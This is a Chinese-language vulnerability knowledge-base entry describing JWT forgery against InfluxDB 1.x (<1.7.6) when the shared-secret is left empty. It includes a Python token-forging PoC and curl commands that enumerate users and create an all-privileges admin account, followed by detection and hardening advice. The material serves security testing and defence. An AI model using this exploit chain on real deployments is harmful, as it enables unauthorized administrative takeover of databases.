---
id: web-generic-influxdb-empty-shared-secret-jwt-admin-forgery
title: InfluxDB 1.x 空 shared-secret 伪造 JWT：默认空字符串作 HMAC 密钥，签发任意用户令牌并创建管理员
type: scenario
domain: web
path: web/generic/jwt
technique: influxdb-empty-shared-secret-jwt-forgery-admin
tags:
- jwt
- hs256
- empty-secret
- influxdb
- auth-bypass
- privilege-escalation
- default-config
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-17'
affected_versions: < 1.7.6
verification:
  verified_by: verifier-V881
  verified_at: '2026-11-17T00:38:16+08:00'
  notes: 已对照原文核对：空 shared-secret 作为 HS256 密钥、username 声明信任、用户名枚举、1.7.6 版本边界（<1.7.6 默认空串；>1.7.6 空串时关闭 JWT）与 CREATE USER 提权链均与原文一致；版本已按原文设 <1.7.6。本文无本地图片（外链 CSDN 图未下载），PoC 未实跑。
url: /docs/web/generic/jwt/web-generic-influxdb-empty-shared-secret-jwt-admin-forgery/
draft: false
kb_aliases:
- InfluxDB JWT 伪造
- shared-secret 空字符串
- influxdb 认证绕过
- 伪造 token 创建管理员
- InfluxQL CREATE USER
---

## 一句话结论

InfluxDB 1.x 在未配置 `[http] shared-secret` 时用空字符串作为 JWT 的 HMAC-SHA256 密钥，攻击者据此离线签发任意 `username` 的合法 token；只要目标存在同名用户（管理员用户名可枚举），即可通过 JWT 认证调用 `/query` 接口，进而执行 `CREATE USER ... WITH ALL PRIVILEGES` 建立自己的管理员账户。

## 原理

- **JWT 签名依赖共享密钥**：HS256 的签名是 `HMAC-SHA256(base64url(header) + "." + base64url(payload), shared-secret)`。持有密钥的一方能签发任意 payload；服务端只验证签名与声明，无法区分令牌是否由自己签发。
- **InfluxDB 1.x 的默认密钥是空字符串**：开启 `auth-enabled = true` 后，InfluxDB 支持 `u/p` 参数、Basic Auth 与 JWT 三种认证方式；JWT 用 `[http] shared-secret` 生成和校验签名，而 1.7.6 以下版本该配置缺省为空字符串——等于密钥公开。
- **服务端信任 token 中的 username**：JWT 通过校验后，InfluxDB 读取 payload 的 `username` 字段作为请求身份并在后续业务逻辑中使用；因此伪造 `username=admin`（或任一已存在管理员）即可获得该用户权限。
- **用户名可枚举**：不知道管理员名时，用常见管理员用户名、数据库名等候选逐个签发 token 尝试，直到请求被接受；数据库名等线索可从 `/debug/vars` 等未受保护的接口收集。
- **两条利用路径**：若 `auth-enabled = false`（默认未开启认证），直接调 `/query` 即可建管理员；若开启了认证但 `shared-secret` 为空，则伪造 JWT 通过认证后建管理员。
- **版本差异**：1.7.6 以下默认空字符串可用；1.7.6 以上为避免此问题，检测到空 `shared-secret` 时直接关闭 JWT 认证方式，因此该伪造链主要影响 1.7.6 以下的 1.x 部署。

## 触发条件

- 目标为 InfluxDB 1.x（约 < 1.7.6）且 `[http] auth-enabled = true`、`shared-secret` 未修改（空字符串）。
- 攻击者可访问 8086 端口的 HTTP API，目标至少存在一个可猜解或已知的用户名（管理员用户名可枚举）。
- 或者目标未开启 `auth-enabled`，此时无需伪造 token，直接利用 query API。

## 利用步骤

1. 探测版本与认证状态：请求任意 API（如 `/ping`），读取响应头 `X-Influxdb-Version`；访问 `/query?q=SHOW USERS` 观察是否返回 401/403。
2. 若未开启认证，直接执行 `SHOW USERS`、`SHOW DATABASES`，然后创建管理员（步骤 5）。
3. 若开启认证，收集候选用户名：常见管理员名（admin、root、influxdb、administrator、telegraf 等）、`/debug/vars` 暴露的数据库名与配置信息、其他信息泄露接口。
4. 对每个候选用户名，用空字符串密钥在本地生成 HS256 JWT（payload 含 `username`），以 `Authorization: Bearer <token>` 调用 `/query?q=SHOW USERS` 等接口；返回 200 即命中有效用户名。
5. 用命中的 token 创建管理员：`CREATE USER <name> WITH PASSWORD '<password>' WITH ALL PRIVILEGES`；之后用新账户正常登录并管理数据库。
6. 记录版本、认证配置表现、枚举命中用户与创建管理员的请求响应作为证据。

## PoC

```python
import base64, hmac, hashlib, json, time

def b64(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge(username):
    header = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    payload = b64(json.dumps({"username": username, "exp": int(time.time()) + 3600}).encode())
    msg = header + b"." + payload
    sig = b64(hmac.new(b"", msg, hashlib.sha256).digest())  # 空 shared-secret
    return (msg + b"." + sig).decode()

print(forge("admin"))
```

```bash
# 用伪造 token 验证并创建管理员
curl -s -H "Authorization: Bearer <伪造token>" \
  -XPOST 'http://target:8086/query' --data-urlencode 'q=SHOW USERS'

curl -s -H "Authorization: Bearer <伪造token>" \
  -XPOST 'http://target:8086/query' \
  --data-urlencode "q=CREATE USER attacker WITH PASSWORD 'P@ssw0rd!' WITH ALL PRIVILEGES"

# 若目标未开启 auth-enabled，直接执行
curl -s -XPOST 'http://target:8086/query' --data-urlencode 'q=SHOW USERS'
```

## 变体与关联

- 变体：管理员用户名未知时先枚举（admin/root/influxdb 等），或把 `username` 换成普通用户可先拿低权限，再寻找提权面；若版本 > 1.7.6 且 shared-secret 为空，JWT 认证被关闭，但若 auth 未开启仍有未授权 query API 可用。
- 关联：[[web-generic-jwt-weak-hmac-key-bruteforce]]（已知 token 离线爆破弱密钥）、[[web-generic-jwt-xiaozhi-default-hs256-secret-forgery]]（产品默认密钥回退的同类问题）、[[web-generic-influxdb-debug-endpoints-info-disclosure-query-api]]（版本/用户/数据库等信息收集）。
- 边界：若部署方设置了足够随机的 `shared-secret`，伪造不可行，需转为口令爆破或其它漏洞；JWT payload 字段名在不同版本可能不同，需按实际报错调整。

## 检测与防御

- 配置：开启 `auth-enabled = true`，并将 `[http] shared-secret` 设为足够长的随机字符串；开启 `pprof-auth-enabled = true` 保护 debug 接口；不将 8086 端口暴露到公网。
- 版本：升级到 1.7.6 以上可让空 `shared-secret` 时禁用 JWT 认证，但根治仍是显式配置强密钥。
- 检测：审计 API 日志中 `Authorization: Bearer` 的异常请求、`SHOW USERS` 高频探测、来自非采集器 IP 的 `CREATE USER`/`DROP` 语句；监控 `/debug/vars` 等接口的未授权访问。
- 运营：定期核对 `SHOW USERS` 与管理员权限，发现未知账户立即禁用并轮换密钥。
